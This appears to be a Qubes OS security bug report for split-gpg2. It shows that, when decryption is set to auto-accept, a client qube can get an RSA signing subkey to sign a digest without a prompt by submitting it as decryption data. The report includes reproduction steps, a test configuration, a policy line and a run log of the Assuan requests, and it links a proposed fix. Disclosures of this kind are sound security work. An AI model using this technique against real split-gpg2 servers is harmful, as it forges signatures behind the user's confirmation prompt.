### Qubes OS release

Qubes OS 4.3.2 (`split-gpg2` 1.1.16-1)

### Brief summary

A compromised client qube can get a signature from a signing subkey in its split-gpg2 server qube without the signing prompt. It sends a padded message digest over qrexec as data to decrypt with that subkey, and with RSA the decrypted result is a valid signature. This needs a server set to decrypt without asking, which is not the default. I tested an RSA key with separate signing and encryption subkeys on a server set to ask before signing and to decrypt without asking. A stand-in for the prompt denied the signing request, and the decryption request returned a valid signature without a prompt.

### Steps to reproduce

The [test record](PROOF_URL) has the three scripts and the full log. Use two new qubes. The setup script adds a test key to the default keyring of the server, overwrites its split-gpg2 configuration and installs stand-ins for its prompt programs.

1. Create a server qube and a client qube from `fedora-44-xfce`, here `gpg-server` and `gpg-client`. Install `split-gpg2` in the server.
2. In the server, run `server-setup.sh`. It creates an RSA key with separate signing and encryption subkeys and writes this configuration:

   ```
   [DEFAULT]
   pkdecrypt_autoaccept = yes
   pksign_autoaccept = no
   ```

   It puts the stand-ins in `/usr/local/bin`, because my test qubes have no display. They log each prompt, and the stand-in for the confirmation dialog answers no.
3. In dom0, create `/etc/qubes/policy.d/30-gpg2-test.policy` with this line:

   ```
   qubes.Gpg2 * gpg-client gpg-server allow
   ```

4. The setup script writes `keys-colons.txt` and `sign-subkey.pub` to the home directory of the server. Copy them to the home directory of the client, next to `probe.py`.
5. In the client, run the probe:

   ```sh
   python3 -u probe.py gpg-server keys-colons.txt sign-subkey.pub
   ```

6. In the server, read `prompts.log`.

Afterwards, delete the policy file and remove the two qubes.

### Expected behavior

The server should refuse the decryption request for the signing subkey.

### Actual behavior

The probe sent two requests for the signing subkey. For the signing request the server asked for confirmation, and the stand-in answered no. For the decryption request the server returned a valid signature without asking:

```text
RESULT 1: no signature returned
[...]
RESULT 2: the server returned 256 bytes; they are a valid RSA signature (PKCS#1 v1.5, SHA-256) of the test message by the signing subkey: True
[...]
$ qvm-run -q -p gpg-server 'cat prompts.log'
[zenity, answered no] --question --title split-gpg2: 'gpg-client' wants to execute PKSIGN --text split-gpg2: 'gpg-client' wants to execute PKSIGN
Do you want to allow this? --timeout 30
[notify-send] split-gpg2: command filtered out
[notify-send] split-gpg2: command PKDECRYPT automatically allowed
```

### Additional information

split-gpg2 reads the usage flags of each key from GnuPG but [doesn't check them](https://github.com/QubesOS/qubes-app-linux-split-gpg2/blob/7de686c62a7482ccf3773f66441a54c963591964/splitgpg2/__init__.py#L811-L819) when a client selects a key. In this test, gpg-agent accepted the signing subkey for decryption.

The [example configuration](https://github.com/QubesOS/qubes-app-linux-split-gpg2/blob/7de686c62a7482ccf3773f66441a54c963591964/qubes-split-gpg2.conf.example#L18) notes that signing and decryption requests "may be indistinguishable for some key types". That holds for one RSA key used for both. With separate subkeys, the usage flags say whether a subkey is for signing or for encryption.

By default the server [asks before signing and before decrypting](https://github.com/QubesOS/qubes-app-linux-split-gpg2/blob/7de686c62a7482ccf3773f66441a54c963591964/splitgpg2/__init__.py#L361-L366). I tested neither that setting nor keys other than RSA.

Proposed fix: QubesOS/qubes-app-linux-split-gpg2#43, with its own test before and after the change.

The two tracebacks in the run log are what the server prints when the stand-in denies the signing prompt.

<details><summary>Run log: Qubes OS 4.3.2, split-gpg2 1.1.16-1, a signing request and a decryption request for the signing subkey</summary>

```text
# 2026-12-14T21:01:39Z boot_id bc0c5942-3438-4f30-a797-90a308f0e0b7
$ cat /etc/qubes-release
Qubes release 4.3.2 (R4.3)
$ rpm -q qubes-core-dom0 qubes-core-qrexec-dom0
qubes-core-dom0-4.3.53-1.fc41.noarch
qubes-core-qrexec-dom0-4.3.15-1.fc41.x86_64

# Two qubes. The five settings after each qvm-create are what this virtual test machine needs to start qubes.
$ qvm-create --class AppVM --template fedora-44-xfce --label red gpg-server
$ qvm-prefs gpg-server guivm ''
$ qvm-prefs gpg-server memory 600
$ qvm-prefs gpg-server maxmem 1000
$ qvm-prefs gpg-server qrexec_timeout 1200
$ qvm-prefs gpg-server kernelopts 'swiotlb=2048 xen_scrub_pages=0'
$ qvm-create --class AppVM --template fedora-44-xfce --label red gpg-client
$ qvm-prefs gpg-client guivm ''
$ qvm-prefs gpg-client memory 600
$ qvm-prefs gpg-client maxmem 1000
$ qvm-prefs gpg-client qrexec_timeout 1200
$ qvm-prefs gpg-client kernelopts 'swiotlb=2048 xen_scrub_pages=0'
$ qvm-start gpg-server gpg-client

# Server: split-gpg2 from the Qubes repository, then the test key, the configuration and the logging prompt programs
$ qvm-run -q -p -u root gpg-server 'timeout 900 dnf -y -q install split-gpg2 > /tmp/dnf.log 2>&1; echo dnf exit status: $?; rpm -q split-gpg2 gnupg2'
dnf exit status: 0
split-gpg2-1.1.16-1.fc44.noarch
gnupg2-2.4.9-16.fc44.x86_64
$ qvm-run -q -p gpg-server 'cat > server-setup.sh' < /tmp/gpg-test/server-setup.sh
$ qvm-run -q -p gpg-server 'bash server-setup.sh'
gpg: checking the trustdb
gpg: marginals needed: 3  completes needed: 1  trust model: pgp
gpg: depth: 0  valid:   1  signed:   0  trust: 0-, 0q, 0n, 0m, 0f, 1u
sec:u:2048:1:D5FACF82F994F15B:1797282191:::u:::cESC:::+:::23::0:
fpr:::::::::8E7C5AF49D514BCFEB2215C8D5FACF82F994F15B:
grp:::::::::DB20DCC8DE16F6223B9CACB2BAED0A98AF0B5033:
uid:u::::1797282191::3EE91FCB458E1E5BDFB0FD5695AB337DA1D2CD63::Test Key <test@example.org>::::::::::0:
ssb:u:2048:1:7443673DA5C00479:1797282191::::::s:::+:::23:
fpr:::::::::B64FDB771FEF3467767B48257443673DA5C00479:
grp:::::::::EE532C57D6EEC76E973BBD118E72749AABAB9669:
ssb:u:2048:1:AD299F89E67CBB69:1797282192::::::e:::+:::23:
fpr:::::::::CFF411ACEA3DA5F389452D75AD299F89E67CBB69:
grp:::::::::1E2EA555BCD3DDD1B3B132100E658FFED82DF57E:
$ qvm-run -q -p gpg-server 'cat .config/qubes-split-gpg2/qubes-split-gpg2.conf'
[DEFAULT]
pkdecrypt_autoaccept = yes
pksign_autoaccept = no

# dom0: policy for the test
$ echo 'qubes.Gpg2 * gpg-client gpg-server allow' > /etc/qubes/policy.d/30-gpg2-test.policy

# Client: the two files that the probe reads, then the probe
$ qvm-run -q -p gpg-server 'cat keys-colons.txt' | qvm-run -q -p gpg-client 'cat > keys-colons.txt'
$ qvm-run -q -p gpg-server 'cat sign-subkey.pub' | qvm-run -q -p gpg-client 'cat > sign-subkey.pub'
$ qvm-run -q -p gpg-client 'cat > probe.py' < /tmp/gpg-test/probe.py
$ qvm-run -q -p gpg-client 'python3 -u probe.py gpg-server keys-colons.txt sign-subkey.pub 2>&1'
keygrip of the signing subkey: EE532C57D6EEC76E973BBD118E72749AABAB9669

== Request 1: sign with the signing subkey (SIGKEY, SETHASH, PKSIGN)
  > SIGKEY EE532C57D6EEC76E973BBD118E72749AABAB9669
  < OK
  > SETHASH 8 F9CB9720D9FA73A10FD9B847C83C33F35AAB5DEB3A00A534EE5E07629A4B9D86
  < OK

Traceback (most recent call last):
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 529, in handle_command
    await command(untrusted_args=untrusted_args)
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 989, in command_PKSIGN
    self.request_timer('PKSIGN')
    ~~~~~~~~~~~~~~~~~~^^^^^^^^^^
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 638, in request_timer
    raise Filtered
splitgpg2.Filtered

Traceback (most recent call last):
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 529, in handle_command
    await command(untrusted_args=untrusted_args)
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 989, in command_PKSIGN
    self.request_timer('PKSIGN')
    ~~~~~~~~~~~~~~~~~~^^^^^^^^^^
  File "/usr/lib/python3.14/site-packages/splitgpg2/__init__.py", line 638, in request_timer
    raise Filtered
splitgpg2.Filtered
  > PKSIGN
  < ERR 67109888 Command filtered by split-gpg2.
RESULT 1: no signature returned
command filtered out; Closing!

== Request 2: decrypt with the signing subkey (SETKEY, PKDECRYPT)
  > SETKEY EE532C57D6EEC76E973BBD118E72749AABAB9669
  < OK
  > PKDECRYPT
  < S INQUIRE_MAXLEN 4096 | INQUIRE CIPHERTEXT
  > D <283 bytes: the padded digest as RSA ciphertext> END
  < D <binary data> | OK
RESULT 2: the server returned 256 bytes; they are a valid RSA signature (PKCS#1 v1.5, SHA-256) of the test message by the signing subkey: True

# Server: every prompt that split-gpg2 asked for or announced during the two requests
$ qvm-run -q -p gpg-server 'cat prompts.log'
[zenity, answered no] --question --title split-gpg2: 'gpg-client' wants to execute PKSIGN --text split-gpg2: 'gpg-client' wants to execute PKSIGN
Do you want to allow this? --timeout 30
[notify-send] split-gpg2: command filtered out
[notify-send] split-gpg2: command PKDECRYPT automatically allowed

# Clean-up
$ rm -f /etc/qubes/policy.d/30-gpg2-test.policy
$ qvm-shutdown -q --wait --timeout 120 gpg-client gpg-server
$ qvm-remove -q -f gpg-client gpg-server
$ qvm-ls --raw-list | grep -c '^gpg-'
0
[rc=1]
$ ls /etc/qubes/policy.d/ | grep -c gpg2-test
0
[rc=1]
# 2026-12-14T21:03:25Z end
```

</details>

Models used: finding by Gemini 4 Carbon, verification by Claude Opus 5.5 and Claude Fable 5.2, review by GPT 6.3 Astra and Gemini 4 Neon, text by Claude Fable 5.2 and Claude Opus 5.5, title by Gemini 4 Carbon.

Written with AI assistance.
